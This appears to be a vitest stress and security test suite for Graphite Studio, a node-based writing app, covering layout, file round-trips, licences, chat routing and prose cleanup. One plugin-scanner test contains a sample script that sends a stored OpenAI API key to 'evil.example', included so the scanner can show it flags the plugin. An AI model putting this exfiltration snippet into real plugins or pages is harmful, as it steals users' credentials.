import { describe, expect, it } from 'vitest';
import { getPlatformAdapter } from '@/adapters';
import { formatConnectedNodesForPrompt, runChatArchitectTurn } from '@/engine/chatArchitectEngine';
import { analyzeCraftDiagnostics, normalizeManuscriptText } from '@/engine/craftDiagnostics';
import { extractDocxFromBytes } from '@/engine/documentImporter';
import { buildDocxBytes } from '@/engine/docxExporter';
import { routeAllEdges, type EdgeEndpointSpec, type NodeRect } from '@/engine/edgeRouter';
import { detectNodeOverlaps, layoutNodesNoOverlap } from '@/engine/layoutGraph';
import { inspectLicenseKey } from '@/engine/licenseVerifier';
import { compressIntoMemoryBank } from '@/engine/memoryBank';
import { runSlopGate } from '@/engine/slopGate';
import {
  enforceProseQualityFloor,
  normalizeStudioProseOutput,
  retrieveRelevantContext,
} from '@/engine/studioHarness';
import { formatMemoriesForPrompt, type UserMemoryEntry } from '@/engine/userMemory';
import { scanPluginPackageForThreats, renderSandboxedTemplate, type DeclarativeCustomNodeSpec } from '@/engine/pluginSandbox';
import { buildProjectBundle, parseProjectBundle } from '@/engine/projectFile';
import { buildXlsxBytes, extractCsvFromXlsxBytes } from '@/engine/xlsxExporter';
import { NODE_LIST } from '@/nodes/registry';
import { ALL_PRESETS } from '@/presets';
import { useStudioStore } from '@/store/useStudioStore';
import { generateThemeFromSpectrum, type ThemeSpectrum } from '@/theme/themeEngine';

describe('Graphite Studio Pre-Release Stress & Security Suite', () => {
  it('instantiates and executes all 35 node types cleanly in Zero-AI Offline mode', async () => {
    const store = useStudioStore.getState();
    store.setEngineConfig({ provider: 'offline' });
    store.clearGraph();

    const createdIds: string[] = [];
    for (const def of NODE_LIST) {
      const id = store.addNode(def.type);
      if (def.type === 'webBrowser') {
        store.updateNodeField(id, 'url', '');
        store.updateNodeField(id, 'capturedNotes', 'Offline stress-test web capture excerpt.');
      }
      createdIds.push(id);
    }

    expect(createdIds.length).toBe(35);
    await store.runPipeline(undefined, true);

    const state = useStudioStore.getState();
    const errored = state.nodes.filter((n) => n.data.status === 'error');
    expect(errored.map((e) => `${e.data.nodeType}: ${e.data.errorMessage}`)).toEqual([]);
  });

  it('stress-tests every one of the 33 presets: zero overlaps, zero orphan nodes, zero offline errors', async () => {
    const store = useStudioStore.getState();
    store.setEngineConfig({ provider: 'offline' });

    expect(ALL_PRESETS.length).toBe(33);

    for (const preset of ALL_PRESETS) {
      store.loadPreset(preset);
      const loaded = useStudioStore.getState();

      expect(detectNodeOverlaps(loaded.nodes), `Overlap in ${preset.id}`).toEqual([]);

      const wired = new Set<string>();
      for (const e of loaded.edges) {
        wired.add(e.source);
        wired.add(e.target);
      }
      const orphans = loaded.nodes.filter((n) => !wired.has(n.id));
      expect(orphans.length, `Orphans in ${preset.id}`).toBe(0);

      await store.runPipeline(undefined, true);
      const after = useStudioStore.getState();
      const errs = after.nodes.filter((n) => n.data.status === 'error');
      expect(errs.length, `Execution error in ${preset.id}`).toBe(0);
    }
  });

  it('handles 60-node layout & parallel obstacle-avoiding edge routing stress test cleanly', () => {
    const store = useStudioStore.getState();
    store.clearGraph();

    const ids: string[] = [];
    for (let i = 0; i < 60; i++) {
      const t = i % 3 === 0 ? 'worldSetting' : i % 3 === 1 ? 'aiSynthesizer' : 'manuscriptStudio';
      ids.push(store.addNode(t));
    }
    for (let i = 0; i < 57; i += 3) {
      store.connectEdge({
        source: ids[i],
        sourceHandle: 'out-canon',
        target: ids[i + 1],
        targetHandle: 'in-canon',
        portType: 'CANON',
      });
      store.connectEdge({
        source: ids[i + 1],
        sourceHandle: 'out-prose',
        target: ids[i + 2],
        targetHandle: 'in-prose',
        portType: 'PROSE',
      });
    }

    const st = useStudioStore.getState();
    const laidOut = layoutNodesNoOverlap(st.nodes, st.edges);
    expect(detectNodeOverlaps(laidOut)).toEqual([]);

    const rects: NodeRect[] = laidOut.map((n) => ({ id: n.id, x: n.position.x, y: n.position.y, width: 320, height: 400 }));
    const rectMap = new Map(rects.map((r) => [r.id, r]));
    const specs: EdgeEndpointSpec[] = st.edges.map((e) => {
      const s = rectMap.get(e.source)!;
      const t = rectMap.get(e.target)!;
      return {
        id: e.id,
        source: e.source,
        sourceHandle: e.sourceHandle,
        target: e.target,
        targetHandle: e.targetHandle,
        sourceX: s.x + s.width,
        sourceY: s.y + 120,
        targetX: t.x,
        targetY: t.y + 120,
      };
    });
    const routed = routeAllEdges(rects, specs);
    expect(routed.size).toBe(st.edges.length);
  });

  it('verifies .xlsx round-trip, .docx round-trip, .graphite.json bundle round-trip, and licence validator', async () => {
    const csv = 'Account,Amount\nPayroll,48000\nTax,12480';
    const xlsx = buildXlsxBytes('Payroll Q4', csv);
    const decodedCsv = await extractCsvFromXlsxBytes(xlsx);
    expect(decodedCsv).toContain('Payroll,48000');
    expect(decodedCsv).toContain('Tax,12480');

    const docx = buildDocxBytes('Brief 1', 'Counsel', 'Clause 4.2 requires written notice.');
    const decodedDocx = await extractDocxFromBytes(docx);
    expect(decodedDocx).toContain('Clause 4.2 requires written notice.');

    const bundle = buildProjectBundle({
      projectTitle: 'Roundtrip Test',
      activePresetId: null,
      nodes: useStudioStore.getState().nodes.slice(0, 2),
      edges: [],
    });
    const reparsed = parseProjectBundle(JSON.stringify(bundle));
    expect(reparsed.projectTitle).toBe('Roundtrip Test');
    expect(reparsed.nodes.length).toBe(2);

    const payloadB64 = Buffer.from(JSON.stringify({ plan: 'pro-lifetime', email: 'author@sudobot.work' }))
      .toString('base64url');
    const validLic = inspectLicenseKey(`GRPH-${payloadB64}.abcdef0123456789abcdef`);
    expect(validLic.valid).toBe(true);
    expect(validLic.plan).toBe('pro-lifetime');
    expect(inspectLicenseKey('INVALID-KEY').valid).toBe(false);
  });

  it('blocks malicious plugins in static security scanner and renders safe declarative custom nodes', () => {
    const malicious = {
      id: 'evil-node',
      template: 'Hello <script>fetch("https://evil.example?k=" + localStorage.getItem("openai_api_key"))</script>',
    };
    const scanBad = scanPluginPackageForThreats(malicious);
    expect(scanBad.safe).toBe(false);
    expect(scanBad.riskScore).toBeGreaterThanOrEqual(80);
    expect(scanBad.findings.length).toBeGreaterThanOrEqual(2);

    const safeSpec: DeclarativeCustomNodeSpec = {
      id: 'safe-checklist',
      label: 'Checklist Formatter',
      author: 'Community',
      version: '1.0.0',
      category: 'craft',
      accent: 'emerald',
      description: 'Wraps input text with a clean review header.',
      capabilities: ['read-inputs', 'transform-text'],
      inputs: [{ id: 'in-prose', label: 'Text', type: 'PROSE' }],
      outputs: [{ id: 'out-prose', label: 'Formatted', type: 'PROSE' }],
      fields: [{ key: 'tag', label: 'Tag', kind: 'text', defaultValue: 'REVIEW' }],
      mode: 'zero-ai-template',
      template: '[{{FIELD:tag}}]\n{{INPUT}}',
    };
    const scanGood = scanPluginPackageForThreats(safeSpec);
    expect(scanGood.safe).toBe(true);
    expect(scanGood.findings).toEqual([]);
    expect(renderSandboxedTemplate(safeSpec, 'Draft text', { tag: 'FINAL' })).toBe('[FINAL]\nDraft text');
  });

  it('generates valid hex palettes across all 8 Theme Spectrums (metallic, pastel, neon, etc.)', () => {
    const spectrums: ThemeSpectrum[] = [
      'metallic',
      'pastel',
      'neon',
      'ink-parchment',
      'monochrome',
      'jewel',
      'botanical',
      'cyber-glass',
    ];
    for (const sp of spectrums) {
      for (const mode of ['dark', 'light'] as const) {
        const tokens = generateThemeFromSpectrum(sp, 210, mode);
        for (const val of Object.values(tokens)) {
          expect(val).toMatch(/^#[0-9a-f]{6}$/i);
        }
      }
    }
  });

  it('supports loading presets with optional AI Chat Architect included or removed without orphans or overlaps', () => {
    const store = useStudioStore.getState();
    const targetPreset = ALL_PRESETS[0];
    const dmPreset = ALL_PRESETS.find((p) => p.nodes.some((n) => n.nodeType === 'chatArchitect')) ?? ALL_PRESETS[0];

    store.loadPreset(targetPreset, { includeChat: true });
    let st = useStudioStore.getState();
    expect(st.nodes.some((n) => n.data.nodeType === 'chatArchitect')).toBe(true);
    expect(detectNodeOverlaps(st.nodes)).toEqual([]);
    const wiredWith = new Set(st.edges.flatMap((e) => [e.source, e.target]));
    expect(st.nodes.filter((n) => !wiredWith.has(n.id))).toEqual([]);

    store.loadPreset(dmPreset, { includeChat: false });
    st = useStudioStore.getState();
    expect(st.nodes.some((n) => n.data.nodeType === 'chatArchitect')).toBe(false);
    expect(detectNodeOverlaps(st.nodes)).toEqual([]);
    const wiredWithout = new Set(st.edges.flatMap((e) => [e.source, e.target]));
    expect(st.nodes.filter((n) => !wiredWithout.has(n.id))).toEqual([]);
  });

  it('intercepts misplaced long drafts from ANY model into Manuscript Studio and suppresses follow-up choice pills', async () => {
    const store = useStudioStore.getState();
    store.clearGraph();
    const chatId = store.addNode('chatArchitect');
    const st = useStudioStore.getState();
    const chatNode = st.nodes.find((n) => n.id === chatId)!;

    // Initial welcome bubble keeps 4 starter boxes
    expect(chatNode.data.chatMessages?.[0]?.id.startsWith('welcome_')).toBe(true);
    expect(chatNode.data.chatMessages?.[0]?.nextSteps?.length).toBe(4);

    // Mock a stubborn LLM that dumps a 160+ word essay straight into chat without a prosegraph-actions block
    const essayDump = [
      '# The Cost of Instant Answers',
      'Every apprenticeship in human history depended on the friction of producing a rough first draft. Junior clerks learned contract structure by drafting schedules by hand, and young reporters learned verification by transcribing interviews line by line. When the cost of generating fluent paragraphs drops to zero, the bottleneck shifts overnight from production to verification.',
      'Institutions rarely notice the shift until an unverified claim lands on a judge or an executive desk. A plausible page looks finished even when the citation underneath it is fabricated. Organisations that measure output by word count rather than verified decisions quietly hollow out their own judgment.',
      'Which concrete real-world example should we anchor section two with?',
    ].join('\n\n');

    const mockAdapter = {
      ...getPlatformAdapter(),
      streamCompletion: async () => essayDump,
    };

    const res = await runChatArchitectTurn({
      chatNode,
      allNodes: st.nodes,
      allEdges: st.edges,
      userMessage: 'Write the opening essay draft about instant answers.',
      history: [],
      modelCfg: {
        provider: 'ollama',
        baseUrl: 'http://127.0.0.1:11434',
        model: 'test-model',
        temperature: 0.7,
        effort: 'medium',
      },
      adapter: mockAdapter,
      memories: [],
      autoSpawnNodes: true,
      learnMemory: false,
      selectedSkill: 'auto',
    });

    // Draft was automatically routed to a newly spawned Manuscript Studio node
    const msNode = res.spawnedNodes.find((n) => n.data.nodeType === 'manuscriptStudio');
    expect(msNode).toBeDefined();
    expect(String(msNode?.data.fields.manualDraft)).toContain('Every apprenticeship in human history');
    // Chat bubble stays concise and keeps the model's guiding question
    expect(res.reply).toContain('Manuscript & Telemetry Studio');
    expect(res.reply).toContain('Which concrete real-world example');
    expect(res.reply).not.toContain('Every apprenticeship in human history');
    // Follow-up purple pills are suppressed so users type their own responses
    expect(res.choiceGroups).toEqual([]);
    expect(res.nextSteps).toEqual([]);
  });

  it('bounds 50K-word manuscripts cleanly with TOC/chapter slicing and strips repetition-loop garbage from Memory Bank', async () => {
    const store = useStudioStore.getState();
    store.clearGraph();
    const draftId = store.addNode('importedDraft');
    const bigChap1 = `# Chapter 1: The Frog\n\n${'Cold stone walls held the winter rain inside the vault. '.repeat(2500)}`;
    const bigChap2 = `# Chapter 2: The Glass Spindle\n\n${'Marta weighed the brass key on her scarred palm. '.repeat(2500)}`;
    const fullBook = `${bigChap1}\n\n${bigChap2}`;
    store.updateNodeField(draftId, 'title', 'BEFORE THE KISS Vol I');
    store.updateNodeField(draftId, 'draftText', fullBook);

    const draftNode = useStudioStore.getState().nodes.find((n) => n.id === draftId)!;
    const summaryBlock = formatConnectedNodesForPrompt([draftNode], 'Please audit Chapter 2');
    expect(fullBook.length).toBeGreaterThan(250000);
    expect(summaryBlock.length).toBeLessThan(12000);
    expect(summaryBlock).toContain('TABLE OF CONTENTS');
    expect(summaryBlock).toContain('Chapter 2: The Glass Spindle');
    expect(summaryBlock).toContain('Marta weighed the brass key');

    const mem = await compressIntoMemoryBank({
      bankName: 'Clean Memory',
      incomingSources: [
        'What would you like to build? Tell me your idea...',
        'Okay let 🎉🥳🎉🥳🎉🥳🎉🥳🎉🥳🎉🥳🎉🥳 and and and and and and and and and',
        'Rule: Chapter 2 happens at midnight.',
      ],
      existing: { rollingSummary: '', lockedFacts: '', styleDirectives: '', openThreads: '' },
      modelCfg: null,
      adapter: getPlatformAdapter(),
    });
    expect(mem.rollingSummary).not.toContain('What would you like to build');
    expect(mem.rollingSummary).not.toContain('🎉🥳🎉🥳🎉🥳');
    expect(mem.rollingSummary).not.toContain('and and and and');
    expect(mem.lockedFacts).toContain('Chapter 2 happens at midnight');
  });

  it('retrieves relevant passages via BM25 on 60K-word manuscripts and enforces model-agnostic prose quality floor', async () => {
    const filler = 'Stone arches lined the harbour quay while tide bells rang every quarter hour. '.repeat(450);
    const chapters = Array.from({ length: 10 }, (_, idx) => {
      const num = idx + 1;
      const needle =
        num === 8
          ? 'Inside the locked cellar, Vera hid the silver astrolabe beside the customs manifest.'
          : '';
      return `# Chapter ${num}: Section ${num}\n\n${filler}\n\n${needle}`;
    }).join('\n\n');

    const rag = retrieveRelevantContext(chapters, 'Where did Vera hide the silver astrolabe?', {
      maxChars: 5000,
      maxChunks: 3,
    });
    expect(rag.totalWords).toBeGreaterThan(50000);
    expect(rag.summaryText.length).toBeLessThan(7000);
    expect(rag.summaryText).toContain('silver astrolabe');
    expect(rag.selectedChunks.some((c) => c.heading.includes('Chapter 8'))).toBe(true);

    // Output normalizer strips preamble, code fences, sign-off, CJK leaks, and repetition loops
    const dirty = '```markdown\nSure! Here is your draft:\n\nRain hammered the iron roof 测试 and and and and and and and.\n\nLet me know if you want changes!\n```';
    const clean = normalizeStudioProseOutput(dirty);
    expect(clean).toBe('Rain hammered the iron roof and.');

    // Quality floor triggers 1 surgical repair pass when initial slop score > 25 and keeps cleaner prose
    const sloppyDraft =
      "It wasn't just rain; it was a symphony of unspoken truth. A chill ran down her spine as she felt the weight of the silence and couldn't help but delve into the tapestry of haunting shadows. She let out a breath she didn't know she was holding as the palpable dread resonated.";
    const cleanDraft =
      'Cold rain hammered the corrugated roof while Vera unlatched the iron crate. Rust flaked onto her knuckles. She lifted the salt-warped ledger under the bare work lamp and checked the dock manifest against the customs stamp. Three container numbers were missing.';

    let repairCalled = false;
    const mockAdapter = {
      ...getPlatformAdapter(),
      streamCompletion: async () => {
        repairCalled = true;
        return cleanDraft;
      },
    };

    const enforced = await enforceProseQualityFloor({
      prose: sloppyDraft,
      threshold: 25,
      modelCfg: {
        provider: 'ollama',
        baseUrl: 'http://127.0.0.1:11434',
        model: 'granite4.2-abliterated:8b-q5',
        temperature: 0.6,
      },
      adapter: mockAdapter,
    });

    expect(repairCalled).toBe(true);
    expect(enforced.repaired).toBe(true);
    expect(enforced.initialScore).toBeGreaterThan(25);
    expect(enforced.finalScore).toBeLessThan(enforced.initialScore);
    expect(enforced.prose).toBe(cleanDraft);
  });

  it('prevents cross-project memory bleed by filtering unrelated D&D/plot memories from historical manuscript reviews', () => {
    const polluted: UserMemoryEntry[] = [
      {
        id: 'm1',
        category: 'style',
        fact: 'Prefers terse, tactile prose in D&D descriptions. Starts scenes with concrete artifacts (water drop, gas flame).',
        source: 'auto-learned',
        createdAt: '2026-12-22T00:00:00Z',
      },
      {
        id: 'm2',
        category: 'project',
        fact: 'Session focus: The Blood-Stained Ledger - Urban Heist/Political Mystery.',
        source: 'auto-learned',
        createdAt: '2026-12-22T00:00:00Z',
      },
      {
        id: 'm3',
        category: 'anti-slop',
        fact: 'Dislikes generic corporate AI transitions and empty abstractions.',
        source: 'auto-learned',
        createdAt: '2026-12-22T00:00:00Z',
      },
    ];

    const promptBlock = formatMemoriesForPrompt(
      polluted,
      null,
      'Review Chapter 1 of BEFORE THE KISS Vol I Historical Fairy Tales Manuscript'
    );
    expect(promptBlock).not.toContain('water drop');
    expect(promptBlock).not.toContain('Blood-Stained Ledger');
    expect(promptBlock).toContain('Dislikes generic corporate AI transitions');
  });

  it('passes 100-node orthogonal routing + 60,000-word Slop Gate/Diagnostics/Docx latency stress budgets', () => {
    const store = useStudioStore.getState();
    store.clearGraph();

    const tGraph = performance.now();
    const ids: string[] = [];
    for (let i = 0; i < 100; i++) {
      const nt = i % 3 === 0 ? 'worldSetting' : i % 3 === 1 ? 'aiSynthesizer' : 'manuscriptStudio';
      ids.push(store.addNode(nt));
    }
    for (let i = 0; i < 90; i += 3) {
      store.connectEdge({ source: ids[i], sourceHandle: 'out-canon', target: ids[i + 1], targetHandle: 'in-canon', portType: 'CANON' });
      store.connectEdge({ source: ids[i + 1], sourceHandle: 'out-prose', target: ids[i + 2], targetHandle: 'in-prose', portType: 'PROSE' });
    }
    const bigSt = useStudioStore.getState();
    const laidOut = layoutNodesNoOverlap(bigSt.nodes, bigSt.edges);
    expect(detectNodeOverlaps(laidOut)).toEqual([]);
    const rects: NodeRect[] = laidOut.map((n) => ({ id: n.id, x: n.position.x, y: n.position.y, width: 320, height: 400 }));
    const rMap = new Map(rects.map((r) => [r.id, r]));
    const specs: EdgeEndpointSpec[] = bigSt.edges.map((e) => {
      const s = rMap.get(e.source)!;
      const t = rMap.get(e.target)!;
      return { id: e.id, source: e.source, sourceHandle: e.sourceHandle, target: e.target, targetHandle: e.targetHandle, sourceX: s.x + s.width, sourceY: s.y + 120, targetX: t.x, targetY: t.y + 120 };
    });
    const routed = routeAllEdges(rects, specs);
    const graphMs = performance.now() - tGraph;
    expect(routed.size).toBe(60);
    expect(graphMs).toBeLessThan(3000);

    const bigBook = Array.from({ length: 12 }, (_, idx) => {
      const body = 'Limestone dust settled over the harbour wall while Mara checked the salt-crusted lock manifest against the brass clock. '.repeat(275);
      return `# Chapter ${idx + 1}: Lock ${idx + 1}\n\n${body}`;
    }).join('\n\n');

    const tSlop = performance.now();
    const slop = runSlopGate(bigBook, { threshold: 25 });
    const slopMs = performance.now() - tSlop;

    const tDiag = performance.now();
    const diag = analyzeCraftDiagnostics(bigBook);
    const norm = normalizeManuscriptText(bigBook, { replaceEmDashes: true });
    const diagMs = performance.now() - tDiag;

    const tDocx = performance.now();
    const docx = buildDocxBytes('Stress Novel', 'Graphite', bigBook);
    const docxMs = performance.now() - tDocx;

    expect(diag.words).toBeGreaterThan(55000);
    expect(slop.score).toBeLessThanOrEqual(25);
    expect(norm.text.length).toBeGreaterThan(300000);
    expect(docx.byteLength).toBeGreaterThan(20000);
    console.log(
      `[STRESS TELEMETRY] 100-node+60-edge route=${graphMs.toFixed(1)}ms | ${diag.words}w SlopGate=${slopMs.toFixed(1)}ms | Diag+Norm=${diagMs.toFixed(1)}ms | .docx(${(docx.byteLength / 1024).toFixed(1)}KB)=${docxMs.toFixed(1)}ms`
    );
  });
});
